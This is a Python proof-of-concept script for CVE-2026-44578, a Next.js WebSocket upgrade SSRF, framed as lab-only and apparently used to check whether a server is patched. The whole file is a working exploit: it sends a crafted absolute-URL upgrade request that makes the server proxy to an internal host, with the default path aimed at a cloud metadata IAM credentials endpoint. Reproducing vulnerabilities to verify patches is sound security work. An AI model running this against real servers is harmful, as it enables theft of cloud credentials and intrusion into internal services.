#!/usr/bin/env python3
"""Raw-socket PoC for CVE-2026-44578 (Next.js WebSocket upgrade SSRF).

Lab use ONLY against the self-hosted containers started by docker-compose.vuln.yml.
Exit codes:
  0 = leaked fake internal data (vulnerable)
  2 = connected and blocked / no leak (safe)
  3 = network / connection error before payload delivery (environment error)
  1 = usage / runtime error
"""

import argparse
import socket
import sys


DEFAULT_PATH = "/latest/meta-data/iam/security-credentials/echolab-role"
DEFAULT_SSRF_TARGET = "127.0.0.1:80"
MARKER = "LAB-FAKE-"


def parse_target(target: str, default_port: int = 3000):
    if ":" in target:
        host, port = target.rsplit(":", 1)
        return host, int(port)
    return target, default_port


def build_payload(ssrf_target: str, path: str, host_header: str) -> bytes:
    # Absolute-form request target + WebSocket upgrade headers.
    # Vulnerable Next.js (<=16.2.4) router-server resolves parsedUrl.protocol and blindly
    # proxies the upgrade to the absolute URL (here: the co-located fake metadata service
    # on 127.0.0.1:80). Patched Next.js (>=16.2.5) checks finished/statusCode and refuses.
    path = "/" + path.lstrip("/")
    request = (
        f"GET http://{ssrf_target}{path} HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        "Connection: Upgrade\r\n"
        "Upgrade: websocket\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
        "\r\n"
    )
    return request.encode("ascii", errors="replace")


def main() -> int:
    parser = argparse.ArgumentParser(description="CVE-2026-44578 lab PoC")
    parser.add_argument("--target", default="127.0.0.1:13000", help="host:port of the Next.js server")
    parser.add_argument(
        "--ssrf-target",
        default=DEFAULT_SSRF_TARGET,
        help="internal host:port the Next.js server should proxy to (default 127.0.0.1:80)",
    )
    parser.add_argument("--path", default=DEFAULT_PATH, help="payload path requested via SSRF")
    parser.add_argument("--timeout", type=float, default=5.0)
    parser.add_argument("--quiet", action="store_true")
    args = parser.parse_args()

    host, port = parse_target(args.target)
    host_header = f"{host}:{port}"

    if not args.quiet:
        print(f"[*] target    : {host}:{port}")
        print(
            f"[*] payload   : GET http://{args.ssrf_target}{('/' + args.path.lstrip('/'))} "
            "(Upgrade: websocket)"
        )

    try:
        sock = socket.create_connection((host, port), timeout=args.timeout)
    except OSError as exc:
        print(f"[ERROR] connection failed before payload delivery: {exc}")
        return 3

    try:
        with sock:
            sock.settimeout(args.timeout)
            sock.sendall(build_payload(args.ssrf_target, args.path, host_header))
            chunks = []
            while True:
                try:
                    data = sock.recv(65536)
                except socket.timeout:
                    break
                except ConnectionResetError:
                    break
                if not data:
                    break
                chunks.append(data)
        raw = b"".join(chunks)
    except OSError as exc:
        print(f"[ERROR] socket I/O error: {exc}")
        return 3

    text = raw.decode("utf-8", errors="replace")
    if not args.quiet:
        print("----- raw response -----")
        print(text[:4000] if text else "(empty response)")
        print("------------------------")

    if MARKER in text:
        print("[VULNERABLE] CVE-2026-44578 reproduced: fake internal metadata leaked via WebSocket upgrade SSRF")
        return 0

    print("[SAFE] no fake internal marker in response (patched or blocked at edge)")
    return 2


if __name__ == "__main__":
    sys.exit(main())
